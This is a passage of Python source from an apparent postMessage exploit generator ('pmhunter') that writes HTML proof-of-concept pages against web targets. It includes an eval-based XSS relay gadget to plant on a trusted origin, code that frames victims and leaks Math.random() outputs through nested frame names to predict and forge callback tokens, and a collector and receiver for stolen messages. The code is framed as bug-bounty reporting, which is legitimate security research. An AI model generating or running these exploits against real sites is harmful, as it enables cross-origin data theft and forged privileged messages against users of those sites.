                 _sender_meta(issue, target, fid, "popup + blocking race"), sections, script,
                 buttons='<button onclick="openTarget()">Open target and stall</button>'
                         '<button class="ghost" onclick="race()">Race again</button>')


def build_relay(lis, target, msgs, fid, collector, ctx=None) -> str:
    allowed = []
    for c in lis.origin_checks:
        allowed.extend(c.allowed)
    allowed = U.dedupe(allowed)
    script = _payload_js(lis, fid, collector, msgs) + """
const TARGET = %s;
const ALLOWED = %s;
let win = null;
// The handler trusts a fixed origin, so the message must *originate* there.
// Two ways in, both of which keep the trusted origin on the wire:
//   A. a relay/echo endpoint on the trusted origin that forwards URL parameters
//      via postMessage to its opener/parent
//   B. any XSS on the trusted origin, dropping a one-line relay gadget:
//        <img src onerror="onmessage=(e)=>{eval(e.data.cmd)}">
//      after which everything we post is executed there and forwarded on.
function openTarget() {
  win = window.open(TARGET, 'pmhunter_victim', 'width=900,height=650');
  log('target opened. Now open the relay on ' + (ALLOWED[0] || 'the trusted origin') +
      ' and have it forward one of the payloads below.', 'l-warn');
}
function copyRelay() {
  // JSON.parse for the same reason the null-origin frame uses it: this command
  // is eval'd on the trusted origin, and a "__proto__" key written as a literal
  // there would set a prototype instead of travelling as data.
  const cmd = "top.frames[0].postMessage(JSON.parse(" +
              JSON.stringify(JSON.stringify(PAYLOADS[0].data)) + "), '*')";
  const gadget = '<img src onerror="onmessage=(e)=>{eval(e.data.cmd)}">';
  log('relay gadget to plant on the trusted origin: ' + gadget, 'l-warn');
  log('then post to it: ' + JSON.stringify({ cmd: cmd }), 'l-warn');
}
""" % (U.js_str(target), U.js_str(allowed))
    sections = _evidence_section(lis) + f"""
<h2>Why this is still a finding</h2>
<div class="card"><pre>A strict event.origin check is only a boundary while the trusted origin cannot run
attacker JavaScript. Trusted origins seen here: {html.escape(', '.join(allowed) or 'n/a')}

Report this as a chain, not on its own:
  1. find a relay/echo endpoint on the trusted origin (marketing previews, OAuth
     error pages, login popups) that forwards URL parameters via postMessage, or
  2. find any XSS on the trusted origin and plant the relay gadget, then
  3. show that the privileged handler here executes the forwarded message.</pre></div>"""
    return _page(f"postMessage PoC (trusted-origin relay) - {lis.severity} - {U.host_of(target)}",
                 "Delivery: the message must come from an allow-listed origin. This harness sets "
                 "up the target and prints the relay gadget to plant there.",
                 _meta(lis, target, "trusted-origin relay", ctx), sections, script,
                 buttons='<button onclick="openTarget()">Open target</button>'
                         '<button class="ghost" onclick="copyRelay()">Show relay gadget</button>')


def build_random_token(lis, target, msgs, fid, collector, ctx=None) -> str:
    script = _payload_js(lis, fid, collector, msgs) + """
const TARGET = %s;
// Callback tokens minted with Math.random() are predictable: V8's PRNG state can be
// recovered from a handful of outputs (see PwnFunction/v8-randomness-predictor).
// Leak outputs, solve for the state, then generate the next token locally.
let f;
function start() {
  f = document.getElementById('victim');
  if (!f) { log('!! no victim frame in this page - cannot run', 'l-bad'); return; }
  log('framing target: ' + TARGET);
  f.onload = () => { f.dataset.seen = '1';
                     log('target loaded, reading its frames', 'l-warn');
                     setTimeout(leak, 1200); };   // onload before src, or a fast load is missed
  f.onerror = () => log('!! the target frame failed to load', 'l-bad');
  f.src = TARGET;
  setTimeout(() => { if (!f.dataset.seen) log('no load event yet - framing may be ' +
                     'blocked; re-test with the popup delivery', 'l-warn'); }, 6000);
}
function leak() {
  if (!f) { log('!! open the target first', 'l-bad'); return; }
  try {
    const n = f.contentWindow.length;
    log('nested frames: ' + n, 'l-mut');
    for (let i = 0; i < n; i++) {
      try {
        f.contentWindow[i].location = new URL('receiver.html', location.href).href +
                                      '?leak=' + i;
        log('navigated nested frame ' + i + ' - read its window.name for a raw ' +
            'Math.random() output', 'l-warn');
      } catch (e) { log('frame ' + i + ': ' + e, 'l-bad'); }
    }
  } catch (e) { log(String(e), 'l-bad'); }
}
window.addEventListener('DOMContentLoaded', start);
""" % U.js_str(target)
    sections = _evidence_section(lis) + """
<h2>Victim frame</h2>
<div class="card"><iframe class="target" id="victim" title="target"></iframe></div>
<h2>Recovering the token</h2>
<div class="card"><pre>1. leak several outputs - SDKs that name plugin iframes with the same guid()
   helper hand them to you in window.name once the frame is navigated to your origin
2. force more outputs without reloading (re-init paths such as XFBML.parse()
   destroy and recreate the frames), remembering that internal calls consume
   intervening values your solver must skip
3. convert the leaked names back to floats in [0,1) and solve for the V8 state
   with a Z3-based predictor
4. mint the next token locally and forge the expected callback</pre></div>"""
    return _page(f"postMessage PoC (predictable token) - {lis.severity} - {U.host_of(target)}",
                 "Delivery: leak Math.random() outputs through frame names, predict the next "
                 "callback token, then forge the trusted message.",
                 _meta(lis, target, "Math.random token prediction", ctx), sections, script)


# listener-side builders, keyed by the exploit path choose_exploit_paths emits.
# The sender-side ones (wildcard leak, blocking race) are not here: they are
# driven by generate_for_sender, because what they steal is a message the page
# sends, not one it receives.
BUILDERS = {
    "iframe": build_iframe,
    "popup": build_popup,
    "null-origin": build_null_origin,
    "source-null": build_source_null,
    "proto-pollution": build_proto,
    "relay": build_relay,
    "random-token": build_random_token,
}

# a wildcard message aimed at a frame the page itself created is the one case the
# blocking race applies to - there is a child document to navigate
_CHILD_TARGET_RE = re.compile(r"frames\s*\[|contentWindow|\biframe\b|\bchild\b", re.I)


def generate_for_listener(lis, target: str, outdir: str, collector: str = "",
                          ctx=None, max_messages: int = 40):
    msgs = P.build_messages(lis, max_messages=max_messages) or P.build_generic_messages()
    written = []
    for path in lis.exploit_paths:
        builder = BUILDERS.get(path)
        if builder is None:
            continue
        html_doc = builder(lis, target, msgs, lis.fid, collector, ctx)
        fname = f"{lis.fid}_{path}.html"
        written.append(U.write_file(os.path.join(outdir, fname), html_doc))
    return written


def generate_for_sender(issue, target: str, outdir: str, collector: str = "", ctx=None):
    written = [U.write_file(
        os.path.join(outdir, f"{issue.fid}_wildcard-leak.html"),
        build_wildcard_leak(issue, target, issue.fid, collector, ctx))]
    # The blocking race only has something to race when the message is aimed at a
    # child document this page creates, and it only earns its page when there is
    # something worth stealing.
    if issue.sensitive_hints and _CHILD_TARGET_RE.search(issue.evidence or ""):
        written.append(U.write_file(
            os.path.join(outdir, f"{issue.fid}_blocking-race.html"),
            build_blocking_race(issue, target, issue.fid, collector, ctx)))
    U.write_file(os.path.join(outdir, "receiver.html"), build_receiver(collector))
    return written


def build_index_multi(scans) -> str:
    """One dashboard covering every scanned target."""
    blocks = []
    for scan in scans:
        target = scan.ctx.final_url if scan.ctx is not None and scan.ctx.final_url \
            else scan.target
        rows = _index_rows(scan.sorted_listeners(), scan.senders, scan.poc_files, scan)
        framing = (f"{'framable' if scan.ctx.framable else 'NOT framable'} - "
                   f"{scan.ctx.framable_reason}") if scan.ctx is not None else "unknown"
        blocks.append(
            "<h2>%s</h2><p class='sub'>%s &nbsp;|&nbsp; %d JS assets analysed</p>"
            "<div class=\"card\"><table>"
            "<tr><td>Severity</td><td>Confirmed</td><td>ID</td><td>Origin check</td>"
            "<td>Sink</td><td>Location</td><td>PoC</td></tr>%s</table></div>"
            % (html.escape(target), html.escape(framing), len(scan.assets),
               rows or "<tr><td colspan=7>no findings</td></tr>"))
    return """<!doctype html><html lang="en"><head><meta charset="utf-8">
<title>pmhunter findings</title><style>%s</style></head><body><div class="wrap">
<h1>pmhunter findings</h1>
<p class="sub">%d target(s) &nbsp;|&nbsp; generated %s</p>
%s
<p class="sub">Serve this directory over the pmhunter collector (<code>--serve</code>) so the
receiver page and the canary callbacks work; opening the files straight from disk works for
the iframe/popup PoCs but not for the leak PoC.</p>
</div></body></html>
""" % (STYLE, len(scans), U.now_iso(), "\n".join(blocks))


def _index_rows(findings, senders, files_map, scan=None) -> str:
    rows = []
    for lis in findings:
        links = " ".join(
            '<a href="poc/%s">%s</a>' % (os.path.basename(f),
                                         os.path.basename(f).rsplit("_", 1)[-1][:-5])
            for f in files_map.get(lis.fid, []))
        conf = scan.confirmations.get(lis.fid) if scan is not None else None
        cstate = conf.verdict if conf else "-"
        sink = lis.primary_sink
        rows.append(
            "<tr><td><span class='badge %s'>%s</span></td><td>%s</td><td>%s</td><td>%s</td>"
            "<td>%s</td><td>%s</td><td>%s</td></tr>" % (
                lis.severity, lis.severity, html.escape(cstate), html.escape(lis.fid),
                html.escape(lis.origin_verdict),
                html.escape(f"{sink.name} ({sink.category})" if sink else "-"),
                html.escape(U.clamp(lis.asset_url, 70) + f":{lis.line}"), links))
    for si in senders:
        links = " ".join(
            '<a href="poc/%s">%s</a>' % (os.path.basename(f),
                                         os.path.basename(f).rsplit("_", 1)[-1][:-5])
            for f in files_map.get(si.fid, []))
        rows.append(
            "<tr><td><span class='badge %s'>%s</span></td><td>-</td><td>%s</td><td>sender</td>"
            "<td>postMessage(..., '*')</td><td>%s</td><td>%s</td></tr>" % (
                si.severity, si.severity, html.escape(si.fid),
                html.escape(U.clamp(si.asset_url, 70) + f":{si.line}"), links))
    return "\n".join(rows)
